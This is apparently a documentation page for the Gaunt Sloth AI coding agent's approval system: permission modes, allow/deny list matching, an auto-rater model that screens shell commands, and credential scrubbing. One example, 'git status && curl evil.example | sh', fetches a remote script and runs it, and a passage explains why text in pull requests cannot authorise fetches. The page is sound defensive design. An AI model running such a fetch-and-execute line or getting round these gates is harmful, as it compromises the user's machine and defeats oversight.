A per-command value overrides **only the fields it names**. `"commands": { "pr": { "approvals":
"manual" } }` above says the `pr` command has no business writing files, whatever the root
setting is — and that is *all* it says: the mode changes, and `rater`, `raterTimeoutMs` and the
lists still come from the root.

**Setting a command to `auto`: the file you point it at counts as your own input.** Two commands are
fed by something other than what you type: `exec` runs a prompt file read from disk, and `ask -f`
reads a file and piped stdin. Both reach the agent as *your* side of the conversation, so anything
that treats your words as authority treats those bytes the same way. The one thing that does today is
[the host rule above](#at-auto-a-host-you-named-yourself-is-a-warning-instead-of-a-question): at
`auto`, a host named in that file will let the fetch run without asking you, exactly as if you had
typed the URL. That is what `auto` on a file-fed command means — it is a deliberate setting, not a
default, and the difference from `assisted` is precisely that the file gets to speak for you.

**`review` and `pr` are not in that group, and the difference is who chose the content.** Their diff
— and the pull request description `pr` reads — is fetched by Gaunt Sloth and handed to the agent as
material to *examine*, written by whoever opened the pull request rather than by you. It reaches the
agent as a human turn for want of anywhere else to put it, and it is never read as your own words:
setting `commands.review` or `commands.pr` to `auto` does not let a host mentioned in a diff or a PR
description authorise a fetch.

The lists do not all merge the same way, and the difference is deliberate:

- **`deny` and `escalate` add up**, across every scope and both config layers. A command-specific
  `deny` entry joins the root's rather than standing in for it, and a global config's entries join
  your project's. So a per-command mode can never quietly drop a prohibition you wrote at the root
  — which matters most at `bypass`, where your deny list is nearly the last check left. The flip
  side: **removing an inherited `deny` or `escalate` entry for one command is not expressible.** If
  a command needs to be free of a rule, the rule does not belong at the root.
- **`allow` is replaced** when a command (or the higher config layer) states its own, and inherited
  when it does not. So you *can* narrow what a command runs unprompted — give it its own `allow`
  list, and the root's no longer applies there.

The reason they differ is what each mistake costs you. A missed `allow` entry means one extra
prompt; a missed `deny` entry only leaves the call to whatever your mode would have done with it
anyway. A **too-broad `allow` entry runs, and runs without asking you** — whether the rater still
watches it is the entry's own `rate` (below), which a `glob` or `regexp` entry leaves on. So the
restrictive lists grow across scopes, and the permissive one does not.

### Which entries a mode consults

An entry is compared against a call only where the mode in force **gates** that call. A call the
mode does not gate is approved as it arrives, before any list is read — so how far your three lists
reach is the mode's own row in [the table above](#the-ladder-approvals).

- **A `shell` entry always applies.** The shell is gated at every mode, so a `shell` entry in
  `deny`, `escalate` or `allow` is compared against every command the agent proposes — the `deny`
  list under `bypass` included.
- **A `tool` or `mcpTool` entry applies only where the mode gates that tool.** At `assisted`, `auto`
  and `bypass` the shell is the only gated tool, so an entry naming a tool is compared against
  nothing there — a `deny` entry included. At `manual` and `write` the built-in file tools the mode
  grants also run free and are never compared: `manual` grants the read tools, `write` the read and
  the write tools. So an entry naming a read tool such as `read_file` or `gth_grep` is compared at
  no mode at all.
- **`rate` on a tool entry does nothing at any mode.** The auto-rater reads shell commands only, so
  a `tool` or `mcpTool` entry never produces a rating call, whatever its `rate` says.

So a prohibition you need at `assisted`, `auto` or `bypass` has to name the **command** that would
carry it out. Where it is the tool itself you do not want run, take it away rather than deny it:
leave the server out of `mcpServers`, or the tool out of that command's `builtInTools`
([Tools configuration](../configuration/tools.md)).

`/approvals` reports the refusals in force, not the ones the mode in force can act on, so a
`Denied:` count that includes a tool entry at `assisted` is counting an entry rather than a check
that can fire. It lists each one with the list that holds it — your config's `approvals.deny`, the
refusals you saved to this project with **deny always**, or one held for this session only — and
the number `/approvals undeny <number>` takes to lift it.

### Writing an entry

Every entry in all three lists is the same explicit object. `type`, `matcher` and `pattern` are
**always required** — nothing is inferred, so an entry can only be read one way:

| field | values |
|---|---|
| `type` | `shell` (a command) · `tool` (a built-in or custom tool) · `mcpTool` (a server's tool) |
| `matcher` | `exact` · `glob` · `regexp` · `hint` (`hint` on tool subjects only) |
| `pattern` | the string to compare — or, for `hint`, an object over the tool annotations |
| `server` | **required on `mcpTool`**, and forbidden elsewhere: your own key in `mcpServers`. `"*"` means every server |
| `host` | optional on `tool`/`mcpTool`, exact-match; forbidden on `shell` |
| `rate` | optional; `true` keeps the auto-rater watching a call this entry already approved |

```json
{ "type": "shell",   "matcher": "regexp", "pattern": "^git commit -m \\S" }
{ "type": "tool",    "matcher": "exact",  "pattern": "gth_web_fetch" }
{ "type": "mcpTool", "server": "jira", "matcher": "exact", "pattern": "delete_issue" }
{ "type": "mcpTool", "server": "jira", "matcher": "hint",  "pattern": { "destructiveHint": true } }
```

A `shell` entry is compared at every mode. A `tool` or `mcpTool` entry is compared only where the
mode in force gates that tool, so at `assisted`, `auto` and `bypass` it is not compared at all —
read [Which entries a mode consults](#which-entries-a-mode-consults) before you rely on one.

`exact` and `glob` compare against the whole normalized command (or the whole tool name), not token
by token. The consequence everyone hits first: `npm publish *` does **not** match a bare
`npm publish`, because the space before the `*` is part of the pattern. `npm publish*` matches both,
and is almost always what was meant.

**`exact` is the command, not the start of it.** An `exact` allow entry for `npm test` does not
cover `npm test -- --watch`, and an `exact` deny entry for `npm publish` does not stop
`npm publish --access public`. Use a `glob` when you mean the family. This is the cost the design
accepts, and it is worth what it buys: a missed `allow` entry only asks you, and a missed `deny`
entry leaves the call to whatever your mode would have done with it — while a too-broad `allow`
entry runs, with nothing behind it but the `rate` tripwire, and that only at `assisted` and `auto`.
Under `bypass` your mode would have run it: the `deny` list is one of only two checks left there, so
write globs in it.

**A pattern cannot span a command separator.** No `allow` entry of any matcher matches a command
Gaunt Sloth cannot statically resolve — anything that composes, substitutes or redirects — so
`{ "matcher": "glob", "pattern": "git *" }` never approves `git status && curl evil.example | sh`.
A `deny` or `escalate` entry *may* match such a command, and is compared against every part of it a
shell would run, because a prohibition that catches something unresolvable costs nothing.

### `rate`: keeping the auto-rater on a call you already allowed

An `allow` match settles your part — there is no prompt. Whether the auto-rater still looks at the
call is the entry's own `rate`, honoured at `assisted` and `auto` and **inert at every other
mode**, so no entry can add a model call to `manual` or `write`.

The default follows from how much the entry recorded. A `shell` + `exact` entry recorded the whole
command, so it defaults to `"rate": false` — the common case costs nothing. A `glob` or `regexp`
recorded a shape, and a `tool`/`mcpTool` entry recorded an identity rather than arguments, so both
default to `"rate": true`. Set it explicitly, either way, when you want the other behaviour.

A rated `allow` match is a **tripwire, not a second opinion**: `safe` and `destructive` both run,
because you already authorized the call and the rater does not overrule you by disliking it. Only a
structural attack still halts the run — on the same red banner, since an entry you wrote answers
"may this run" and not "is this command's structure hostile" — and only an irreversible action
still comes to you. An `allow` match also lifts the rule that floors any command naming a host —
which is how a team that fetches from one internal host all day declares it once and stops being
asked.

A `hint` pattern names one or more of `readOnlyHint`, `destructiveHint`, `idempotentHint` and
`openWorldHint`, each mapped to the value it must hold. All of them must match; hints you do not
name are unconstrained; `false` is how you spell negation. An empty object or an unknown name is a
config error rather than a rule that matches everything.

A `regexp` lives inside JSON, so **its backslashes are doubled** — `\\s`, never `\s`. This is worth
saying because `\s` is not a valid JSON escape: the mistake fails the whole config file to parse,
and the error points at a line number rather than at your pattern. Patterns are compiled and
length-checked when the config loads, so one that cannot compile is an error you see at startup.

## Non-interactive runs

Where there is nobody to ask — CI, a one-shot `gth exec` — an escalation is not a prompt: the run
**exits non-zero**, printing the command, its rating and the reason. It never waits, and it never
times out into an approval. The two API servers differ, and neither has a shell tool:
`gth api ag-ui` asks nobody, so a call its approval level would gate elsewhere (a file write at
`manual` or `write`, say) runs without asking; `gth api a2a` ends a task that needs approval as `failed`, unless the caller answers
(see [the next section](#a-served-agent-gth-api-a2a)).

Declare what the pipeline is allowed to run (these entries apply only to commands that run inside
the project; one whose working directory is outside it stops the run below `bypass`, whatever these
entries say):

```json
{
  "approvals": {
    "mode": "assisted",
    "allow": [
      { "type": "shell", "matcher": "exact", "pattern": "npm test" },
      { "type": "shell", "matcher": "exact", "pattern": "npm run build" },
      { "type": "shell", "matcher": "glob", "pattern": "git status*" }
    ]
  },
  "commands": { "exec": { "builtInTools": { "run_shell_command": { "enabled": true } } } }
}
```

## A served agent: `gth api a2a`

A served agent has no shell tool, so the rater and the `attack` check, which judge shell commands,
take no part. The approval level of the serving config (`commands.api.approvals`, or `approvals`)
still decides which tools need approval: at `manual` everything but reading, at `write` everything
but reading and writing files, at `assisted` and `auto` nothing. Your deny list refuses and your
allow list approves first, as everywhere. `commands.api.a2a.approvalMode` decides who answers the
rest:

| Mode | A call that needs approval |
|------|---------------------------|
| `headless` (default), caller does not opt in | Nobody is asked. The task ends as `failed`, naming the call, and nothing runs. |
| `headless` (default), caller opts in | The task waits at `input-required` until the caller approves or refuses that one call. |
| `bypass` | Approved by the server. Refused at startup unless `commands.api.a2a.token` or `verify` is set. |

A caller's answer covers that one call: nothing is remembered for the next one, and nothing is
written to your allow list. How a client opts in and answers is in
[`gth api a2a` → Caller-answered approvals](../COMMANDS.md#caller-answered-approvals). A gth
session calling a served gth through `a2aAgents` opts in, and in `chat` and `code` it always asks
you below `bypass`, whatever the session's rater or allow list would say; see
[approvals the remote agent asks for](../configuration/mcp.md#approvals-the-remote-agent-asks-for).

## What an approved command can see

Approval decides whether a command runs. It does not decide what the command can read once it runs.
**By default, a command the agent runs inherits Gaunt Sloth's environment unchanged, API keys and
tokens included.** That lets a command that runs `gth` itself, or an eval against a live model,
find its keys. It also means an approved `env`, `printenv` or crash dump puts those keys into the
tool result, which is sent to the model provider and saved in session history.

To keep credentials out of commands the agent runs, turn scrubbing on and name what a command may
still see:

```json
{ "commandEnv": { "scrubCredentials": true, "passthrough": ["GH_TOKEN"] } }
```

With scrubbing on, a command that exits non-zero gets one extra line in its result naming the
variables that were removed, so a missing key is visible at once. What counts as a credential, and
the rest of the setting, is in
[Tools configuration](../configuration/tools.md#a-spawned-commands-environment-commandenv).

## Examples

```json
// Approve everything yourself except the agent's own edits inside your working folder
{ "approvals": "write" }

// Rate with a stronger model than the session's
{ "approvals": { "mode": "assisted", "rater": "safety-rater" } }

// Rate every command, and put publishing beyond anything a rating can approve
{ "approvals": { "mode": "auto", "deny": [
  { "type": "shell", "matcher": "glob", "pattern": "npm publish*" },
  { "type": "shell", "matcher": "glob", "pattern": "git push --force*" }
] } }

// Fixed dev commands, no arbitrary shell at all
{ "commands": { "code": { "builtInTools": {
  "gth_checklist": true, "gth_grep": true,
  "run_tests":  { "command": "npm test" },
  "run_lint":   { "command": "npm run lint" },
  "run_build":  { "command": "npm run build" },
  "run_shell_command": false
} } } }

// Cap the output the shell tool feeds back to the model (default 100000 bytes)
{ "commands": { "code": { "builtInTools": {
  "run_shell_command": { "maxOutputBytes": 200000 }
} } } }

// Hand the agent its turn back after 30 seconds instead of two minutes
{ "commands": { "code": { "builtInTools": {
  "run_shell_command": { "detachAfter": 30000 }
} } } }

// In gth exec, let a command without its own timeoutMs live for half an hour
{ "commands": { "exec": { "builtInTools": {
  "run_shell_command": { "unattendedTimeout": 1800000 }
} } } }
```

## Related

- Every `builtInTools` key and its defaults: [Tools configuration](../configuration/tools.md).
- The `/approvals` slash command: [Interactive sessions](interactive-sessions.md#slash-commands).
- Migrating a pre-2.0 `yolo` / `judge` config, or a CFG-26 `mode`/`strictness`/`escalate` one:
  [Migration](../MIGRATION.md#i-approvals-and-the-auto-rater-hard).
- The `code` / `exec` commands and their flags: [Commands](../COMMANDS.md#code).
- Give the agent project rules while it codes: [Code with your rules](code-with-your-rules.md).
